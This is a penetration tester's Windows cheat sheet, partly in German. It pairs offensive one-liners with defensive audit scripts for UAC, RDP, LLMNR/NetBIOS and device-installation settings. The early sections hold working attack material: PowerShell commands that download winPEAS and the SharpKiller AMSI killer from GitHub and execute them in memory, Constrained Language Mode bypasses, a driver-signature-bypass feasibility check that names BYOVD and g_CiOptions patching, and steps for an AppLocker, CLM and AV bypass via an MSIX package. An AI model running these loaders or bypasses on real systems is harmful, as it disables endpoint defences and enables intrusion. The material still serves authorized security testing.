## Useful Links:

- https://github.com/S3cur3Th1sSh1t/PowerSharpPack/tree/master/PowerSharpBinaries
- https://github.com/LuemmelSec/Client-Checker/blob/main/Client-Checker.ps1
- https://raw.githubusercontent.com/itm4n/PrivescCheck/master/PrivescCheck.ps1
- https://www.ransom-check.de/ransomware-check/ - Test Applocker
- https://github.com/wietze/Invoke-ArgFuscator

## Enumeration

<details>
<summary>Execute Winpeas</summary>

```powershell
$url = "https://github.com/carlospolop/PEASS-ng/releases/latest/download/winPEASany_ofs.exe";$wp=[System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest "$url" -UseBasicParsing | Select-Object -ExpandProperty Content)); [winPEAS.Program]::Main("")
```
</details>

<details>
<summary>Check HVCI / VBS / DSE Bypass Feasibility</summary>

If HVCI and VBS are not set to 2 (Running), DSE can be bypassed since no hypervisor (VTL1) is enforcing kernel code integrity. This allows techniques like BYOVD or direct g_CiOptions patching to disable driver signature enforcement.

```powershell
$dg=Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard;$vbs=@{0='Off';1='Configured';2='Running'};$ci=@{0='Off';1='Audit';2='Enforced'};$svc=@{0='None';1='CredentialGuard';2='HVCI';3='SystemGuard'};Write-Host "VBS:        $($dg.VirtualizationBasedSecurityStatus) ($($vbs[[int]$dg.VirtualizationBasedSecurityStatus])) - Virtualization Based Security, isolates critical OS components via hypervisor`nKMCI:       $($dg.CodeIntegrityPolicyEnforcementStatus) ($($ci[[int]$dg.CodeIntegrityPolicyEnforcementStatus])) - Kernel Mode Code Integrity, enforces driver/kernel code signing`nUMCI:       $($dg.UsermodeCodeIntegrityPolicyEnforcementStatus) ($($ci[[int]$dg.UsermodeCodeIntegrityPolicyEnforcementStatus])) - User Mode Code Integrity, enforces userland binary signing (WDAC)`nConfigured: {$($dg.SecurityServicesConfigured -join ',')} ($(($dg.SecurityServicesConfigured|%{$svc[[int]$_]}) -join ',')) - VBS security services enabled in policy [0=None|1=CredentialGuard (LSASS isolation)|2=HVCI (hypervisor kernel code signing)|3=SystemGuard (DRTM boot integrity)]`nRunning:    {$($dg.SecurityServicesRunning -join ',')} ($(($dg.SecurityServicesRunning|%{$svc[[int]$_]}) -join ',')) - VBS security services currently active [0=None|1=CredentialGuard (blocks credential dumping)|2=HVCI (blocks unsigned drivers/BYOVD)|3=SystemGuard (blocks bootkits)]";if($dg.SecurityServicesRunning -notcontains 2 -and $dg.VirtualizationBasedSecurityStatus -ne 2){Write-Host "`n[+] DSE bypass feasible: HVCI not running, no hypervisor (VTL1) enforcing kernel code integrity" -ForegroundColor Green}else{Write-Host "`n[-] DSE bypass blocked: HVCI active, hypervisor (VTL1) enforces kernel code integrity" -ForegroundColor Red}
```
</details>

## AMSI Bypasses

<details>
<summary>Execute SharpKiller</summary>

```powershell
$86d9x07c1yiOz3Vwu = "==gCNsjI..."; # truncated
$url = "https://github.com/S1lkys/SharpKiller/releases/download/1.1/Sharp-Killer.exe"; $cli = New-Object System.Net.WebClient; $sk=[System.Reflection.Assembly]::Load([byte[]]( $cli.DownloadData($url)));$vars = New-Object System.Collections.Generic.List[System.Object];$BindingFlags= [Reflection.BindingFlags] "NonPublic,Static";$sk.EntryPoint.Invoke($null,@(,$passed));
```
</details>

## CLM Bypasses

<details>
<summary>Constrained Language Mode Bypass</summary>

```powershell
$CurrTemp = $env:temp
$CurrTmp = $env:tmp
$TEMPBypassPath = "C:\windows\temp"
$TMPBypassPath = "C:\windows\temp"

Set-ItemProperty -Path 'hkcu:\Environment' -Name Tmp -Value "$TEMPBypassPath"
Set-ItemProperty -Path 'hkcu:\Environment' -Name Temp -Value "$TMPBypassPath"

Invoke-WmiMethod -Class win32_process -Name create -ArgumentList "Powershell.exe"
sleep 5
```
</details>

<details>
<summary>CLM Bypass mit psdl.dll und Process Mitigation Policy</summary>

```powershell
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /U psdl.dll
```
</details>

<details>
<summary>Powershell Logging</summary>

```powershell
[ref].Assembly.GetType('System.Management.Automation.Utils').GetField('cachedGroupPolicySettings','NonPublic,Static').GetValue("")
```
</details>

<details>
<summary>LanguageMode</summary>

```powershell
$ExecutionContext.SessionState.LanguageMode
```
</details>

<details>
<summary>LSA-Schutz PPL und Credential Guard</summary>

```powershell
reg query HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa
```

- RunAsPPL=0 -- LSA Protection is disabled and LSASS runs unprotected
- RunAsPPL=1 -- LSA Protection is enabled with UEFI lock
- RunAsPPL=2 -- LSA Protection is enabled without UEFI lock

When LSA Protection is enabled with UEFI lock (RunAsPPL=1), the state of the protection is stored in a UEFI variable, i.e. in the machine's firmware. Therefore, any subsequent modification of the setting in the registry has no effect on the protection; it will remain active. On the other hand, when LSA Protection is enabled without UEFI lock (RunAsPPL=2), it will be disabled after a reboot as soon as RunAsPPL is set to 0 or deleted.
</details>

## Domain Cached Credentials

<details>
<summary>Check CachedLogonsCount</summary>

```powershell
$regPath = "HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
$regKey = "CachedLogonsCount"
$cachedLogonsCount = Get-ItemProperty -Path $regPath -Name $regKey
Write-Output "CachedLogonsCount: $($cachedLogonsCount.$regKey)"
```
</details>

## UAC Hardening

<details>
<summary>UAC Hardening Audit Script</summary>

```powershell
$hostname = hostname
$key = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"

$checks = @(
    @{ Name = "FilterAdministratorToken";     Expected = 1; Desc = "Admin Approval Mode for the Built-in Administrator account" }
    @{ Name = "EnableUIADesktopToggle";        Expected = 0; Desc = "Allow UIAccess applications to prompt for elevation without using the secure desktop" }
    @{ Name = "ConsentPromptBehaviorAdmin";    Expected = 1; Desc = "Behavior of the elevation prompt for administrators in Admin Approval Mode" }
    @{ Name = "ConsentPromptBehaviorUser";     Expected = 0; Desc = "Behavior of the elevation prompt for standard users" }
    @{ Name = "EnableInstallerDetection";      Expected = 1; Desc = "Detect application installations and prompt for elevation" }
    @{ Name = "ValidateAdminCodeSignatures";   Expected = 1; Desc = "Only elevate executables that are signed and validated" }
    @{ Name = "EnableSecureUIAPaths";          Expected = 1; Desc = "Only elevate UIAccess applications that are installed in secure locations" }
    @{ Name = "EnableLUA";                     Expected = 1; Desc = "Admin Approval Mode for the Built-in Administrator account" }
    @{ Name = "PromptOnSecureDesktop";         Expected = 1; Desc = "Switch to the secure desktop when prompting for elevation" }
    @{ Name = "EnableVirtualization";          Expected = 1; Desc = "Virtualize file and registry write failures to per-user locations" }
)

Write-Host "============================================"
Write-Host " UAC Hardening Audit - $hostname"
Write-Host " $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
Write-Host "============================================"
Write-Host ""

foreach ($check in $checks) {
    $val = (Get-ItemProperty -Path $key -Name $check.Name -ErrorAction SilentlyContinue).($check.Name)
    if ($null -eq $val) {
        $status = "FAIL"
        $detail = "Not set (Expected: $($check.Expected))"
    } elseif ($val -eq $check.Expected) {
        $status = "PASS"
        $detail = "Value: $val"
    } else {
        $status = "FAIL"
        $detail = "Value: $val (Expected: $($check.Expected))"
    }
    Write-Host "[$status] $($check.Desc)"
    Write-Host "        Current: $detail"
    Write-Host ""
}
```
</details>

## Check RDP

<details>
<summary>RDP Security Audit Script</summary>

```powershell
$hostname = hostname
$rdpTcpKey = "HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp"
$tsKey     = "HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server"
$fipsKey   = "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\FipsAlgorithmPolicy"

Write-Host "============================================"
Write-Host " RDP Security Audit - $hostname"
Write-Host " $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
Write-Host "============================================"
Write-Host ""

# --- 1. NLA ---
Write-Host "--- [1] Network Level Authentication (NLA) ---"
Write-Host "Registry: $rdpTcpKey\UserAuthentication"
$nla = (Get-ItemProperty -Path $rdpTcpKey -Name "UserAuthentication" -ErrorAction SilentlyContinue).UserAuthentication
if ($null -eq $nla) {
    Write-Host "[INFO] UserAuthentication key not found. RDP may be disabled."
    Write-Host "       Current: Not set"
} elseif ($nla -eq 1) {
    Write-Host "[PASS] NLA is enforced."
    Write-Host "       Current: $nla"
} else {
    Write-Host "[FAIL] NLA is NOT enforced."
    Write-Host "       Current: $nla (Expected: 1)"
}
Write-Host ""

# --- 2. SSL/TLS ---
Write-Host "--- [2] SSL/TLS Enforcement (Security Layer) ---"
Write-Host "Registry: $rdpTcpKey\SecurityLayer"
$secLayer = (Get-ItemProperty -Path $rdpTcpKey -Name "SecurityLayer" -ErrorAction SilentlyContinue).SecurityLayer
if ($null -eq $secLayer) {
    Write-Host "[INFO] SecurityLayer key not found."
    Write-Host "       Current: Not set"
} elseif ($secLayer -eq 2) {
    Write-Host "[PASS] SSL/TLS is enforced (SecurityLayer = 2)."
    Write-Host "       Current: $secLayer"
} elseif ($secLayer -eq 1) {
    Write-Host "[WARN] SecurityLayer is set to Negotiate (1). SSL is preferred but not enforced."
    Write-Host "       Current: $secLayer (Expected: 2)"
} else {
    Write-Host "[FAIL] RDP Security Layer only (no SSL/TLS)."
    Write-Host "       Current: $secLayer (Expected: 2)"
}
Write-Host ""

# --- 3. Encryption Level ---
Write-Host "--- [3] Encryption Level ---"
Write-Host "Registry: $rdpTcpKey\MinEncryptionLevel"
$encLevel = (Get-ItemProperty -Path $rdpTcpKey -Name "MinEncryptionLevel" -ErrorAction SilentlyContinue).MinEncryptionLevel
$fipsEnabled = (Get-ItemProperty -Path $fipsKey -Name "Enabled" -ErrorAction SilentlyContinue).Enabled
if ($null -eq $encLevel) {
    Write-Host "[INFO] MinEncryptionLevel key not found."
    Write-Host "       Current: Not set"
} elseif ($encLevel -ge 3) {
    $label = if ($encLevel -eq 4) { "FIPS Compliant" } else { "High" }
    Write-Host "[PASS] Encryption Level is '$label' ($encLevel)."
    Write-Host "       Current: $encLevel"
} else {
    $label = if ($encLevel -eq 1) { "Low" } else { "Client Compatible" }
    Write-Host "[FAIL] Encryption Level is '$label' ($encLevel). Expected: 3 (High) or 4 (FIPS)."
    Write-Host "       Current: $encLevel (Expected: >= 3)"
}
if ($fipsEnabled -eq 1) {
    Write-Host "[INFO] FIPS Algorithm Policy is globally enabled."
}
Write-Host ""

# --- 4. Firewall ---
Write-Host "--- [4] RDP Firewall Scope Restriction ---"
$rules = Get-NetFirewallRule -DisplayGroup "Remote Desktop" -ErrorAction SilentlyContinue |
         Where-Object { $_.Enabled -eq "True" -and $_.Direction -eq "Inbound" }
if ($null -eq $rules -or $rules.Count -eq 0) {
    Write-Host "[INFO] No enabled inbound RDP firewall rules found. RDP may be blocked entirely."
} else {
    foreach ($rule in $rules) {
        $filter  = $rule | Get-NetFirewallAddressFilter
        $rAddr   = $filter.RemoteAddress
        Write-Host "[RULE] '$($rule.DisplayName)' (Action: $($rule.Action))"
        if ($rAddr -contains "Any" -or $rAddr -contains "*") {
            Write-Host "[FAIL] Remote scope: ANY. RDP is reachable from all networks."
            Write-Host "       Expected: Restricted to specific subnets or IPs."
        } else {
            Write-Host "[PASS] Remote scope restricted to: $($rAddr -join ', ')"
        }
    }
}
Write-Host ""

# --- 5. Allowed RDP Users ---
Write-Host "--- [5] Users Allowed to Log On via RDP ---"
$rdpGroup   = "Remote Desktop Users"
$members    = Get-LocalGroupMember -Group $rdpGroup -ErrorAction SilentlyContinue
$rdpEnabled = (Get-ItemProperty -Path $tsKey -Name "fDenyTSConnections" -ErrorAction SilentlyContinue).fDenyTSConnections
if ($rdpEnabled -eq 1) {
    Write-Host "[INFO] RDP is disabled (fDenyTSConnections = 1)."
} else {
    Write-Host "[INFO] RDP is enabled (fDenyTSConnections = 0)."
}
Write-Host "[INFO] Members of '$rdpGroup':"
if ($null -eq $members -or $members.Count -eq 0) {
    Write-Host "       (none) - Only local Administrators can connect via RDP."
} else {
    foreach ($m in $members) {
        Write-Host "       $($m.ObjectClass): $($m.Name)"
    }
    $broad = $members | Where-Object {
        $_.Name -match "(?i)(Everyone|Authenticated Users|Domain Users|Jeder|Authentifizierte Benutzer|Domaenen-Benutzer|Domänen-Benutzer)"
    }
    if ($broad) {
        Write-Host "[FAIL] Overly broad group detected: $($broad.Name -join ', ')"
        Write-Host "       Expected: Only explicitly named users or restricted groups."
    } else {
        Write-Host "[PASS] No overly broad groups found in '$rdpGroup'."
    }
}
Write-Host ""
Write-Host "============================================"
Write-Host " Audit Complete"
Write-Host "============================================"
```
</details>

## Check LLMNR / NetBIOS / mDNS

<details>
<summary>LLMNR / mDNS / NetBIOS Audit Script</summary>

```powershell
$hostname = hostname
Write-Host "============================================"
Write-Host " LLMNR / mDNS / NetBIOS Audit - $hostname"
Write-Host " $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
Write-Host "============================================"
Write-Host ""

# LLMNR
$llmnrKey = "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient"
$llmnrName = "EnableMulticast"
Write-Host "Registry: $llmnrKey\$llmnrName"
$llmnrVal = (Get-ItemProperty -Path $llmnrKey -Name $llmnrName -ErrorAction SilentlyContinue).$llmnrName
if ($null -eq $llmnrVal) {
    Write-Host "[FAIL] LLMNR: Registry key not found. LLMNR is active by default."
    Write-Host "        Current: Not set (Expected: 0)"
} elseif ($llmnrVal -eq 0) {
    Write-Host "[PASS] LLMNR is disabled."
    Write-Host "        Current: Value: $llmnrVal"
} else {
    Write-Host "[FAIL] LLMNR is active."
    Write-Host "        Current: Value: $llmnrVal (Expected: 0)"
}
Write-Host ""

# mDNS
$mdnsKey = "HKLM:\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters"
$mdnsName = "EnableMDNS"
Write-Host "Registry: $mdnsKey\$mdnsName"
$mdnsVal = (Get-ItemProperty -Path $mdnsKey -Name $mdnsName -ErrorAction SilentlyContinue).$mdnsName
if ($null -eq $mdnsVal) {
    Write-Host "[FAIL] mDNS: Registry key not found. mDNS is active by default."
    Write-Host "        Current: Not set (Expected: 0)"
} elseif ($mdnsVal -eq 0) {
    Write-Host "[PASS] mDNS is disabled."
    Write-Host "        Current: Value: $mdnsVal"
} else {
    Write-Host "[FAIL] mDNS is active."
    Write-Host "        Current: Value: $mdnsVal (Expected: 0)"
}
Write-Host ""

# NetBIOS
Write-Host "NetBIOS per Adapter (0=Default/Active, 1=Enabled, 2=Disabled):"
Write-Host "Source: Win32_NetworkAdapterConfiguration.TcpipNetbiosOptions"
Write-Host ""
$adapters = Get-CimInstance Win32_NetworkAdapterConfiguration | Where-Object { $_.TcpipNetbiosOptions -ne $null }
if ($adapters.Count -eq 0) {
    Write-Host "[INFO] No adapters with NetBIOS configuration found."
} else {
    foreach ($adapter in $adapters) {
        $nbVal = $adapter.TcpipNetbiosOptions
        if ($nbVal -eq 2) {
            Write-Host "[PASS] $($adapter.Description)"
            Write-Host "        Current: Value: $nbVal (Disabled)"
        } else {
            Write-Host "[FAIL] $($adapter.Description)"
            Write-Host "        Current: Value: $nbVal (Expected: 2)"
        }
        Write-Host ""
    }
}
```
</details>

## Plug & Pwn

<details>
<summary>Device Installation Restrictions Audit Script</summary>

```powershell
$hostname = hostname
$restrictionsKey = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\DeviceInstall\Restrictions"
$coInstallerKey  = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Device Installer"

Write-Host "============================================"
Write-Host " Device Installation Restrictions Audit - $hostname"
Write-Host " $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss'))"
Write-Host "============================================"
Write-Host ""

# --- 1. DenyDeviceClasses ---
Write-Host "--- [1] DenyDeviceClasses ---"
Write-Host "Registry: $restrictionsKey\DenyDeviceClasses"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "DenyDeviceClasses" -ErrorAction SilentlyContinue).DenyDeviceClasses
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. No device classes are blocked."
} else {
    Write-Host "[PASS] DenyDeviceClasses is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 2. DenyDeviceIDs ---
Write-Host "--- [2] DenyDeviceIDs ---"
Write-Host "Registry: $restrictionsKey\DenyDeviceIDs"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "DenyDeviceIDs" -ErrorAction SilentlyContinue).DenyDeviceIDs
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. No device IDs are blocked."
} else {
    Write-Host "[PASS] DenyDeviceIDs is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 3. DenyInstanceIDs ---
Write-Host "--- [3] DenyInstanceIDs ---"
Write-Host "Registry: $restrictionsKey\DenyInstanceIDs"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "DenyInstanceIDs" -ErrorAction SilentlyContinue).DenyInstanceIDs
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. No device instance IDs are blocked."
} else {
    Write-Host "[PASS] DenyInstanceIDs is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 4. DenyRemovableDevices ---
Write-Host "--- [4] DenyRemovableDevices ---"
Write-Host "Registry: $restrictionsKey\DenyRemovableDevices"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "DenyRemovableDevices" -ErrorAction SilentlyContinue).DenyRemovableDevices
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. Removable devices are not blocked."
} else {
    Write-Host "[PASS] DenyRemovableDevices is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 5. AllowDenyLayered ---
Write-Host "--- [5] AllowDenyLayered ---"
Write-Host "Registry: $restrictionsKey\AllowDenyLayered"
$val = (Get-ItemProperty -Path $restrictionsKey -Name "AllowDenyLayered" -ErrorAction SilentlyContinue).AllowDenyLayered
if ($null -eq $val) {
    Write-Host "[FAIL] Not configured. Layered evaluation of Allow/Deny policies is not active."
} else {
    Write-Host "[PASS] AllowDenyLayered is configured."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- 6. DisableCoInstallers ---
Write-Host "--- [6] DisableCoInstallers ---"
Write-Host "Registry: $coInstallerKey\DisableCoInstallers"
$val = (Get-ItemProperty -Path $coInstallerKey -Name "DisableCoInstallers" -ErrorAction SilentlyContinue).DisableCoInstallers
if ($null -eq $val -or $val -eq 0) {
    Write-Host "[FAIL] Co-Installers are enabled. Driver co-installers run as SYSTEM during PnP installation."
    Write-Host "       Current: $(if ($null -eq $val) { 'Not set' } else { $val }) (Expected: 1)"
} else {
    Write-Host "[PASS] Co-Installers are disabled."
    Write-Host "       Current: $val"
}
Write-Host ""

# --- Summary ---
$keyExists = Test-Path $restrictionsKey
if (-not $keyExists) {
    Write-Host "[CRITICAL] Restrictions registry key does not exist. No device installation restrictions are in place."
} else {
    $denyPolicies = @("DenyDeviceClasses", "DenyDeviceIDs", "DenyInstanceIDs", "DenyRemovableDevices")
    $anyDeny = $false
    foreach ($p in $denyPolicies) {
        if ($null -ne (Get-ItemProperty -Path $restrictionsKey -Name $p -ErrorAction SilentlyContinue).$p) {
            $anyDeny = $true
            break
        }
    }
    if (-not $anyDeny) {
        Write-Host "[CRITICAL] No Deny policy is defined. Installation of arbitrary USB devices and drivers is unrestricted."
    }
}
Write-Host ""
Write-Host "============================================"
Write-Host " Audit Complete"
Write-Host "============================================"
```
</details>

## Applocker + CLM + AV Bypass through MSIX Package

1. Copy `MSIX-Applocker-Bypass_1.0.20.0_x64_Debug.msix` to writable folder
2. Start a new CMD terminal
3. Install package
4. It should attach to the CMD Terminal and spawn a new PowerShell terminal
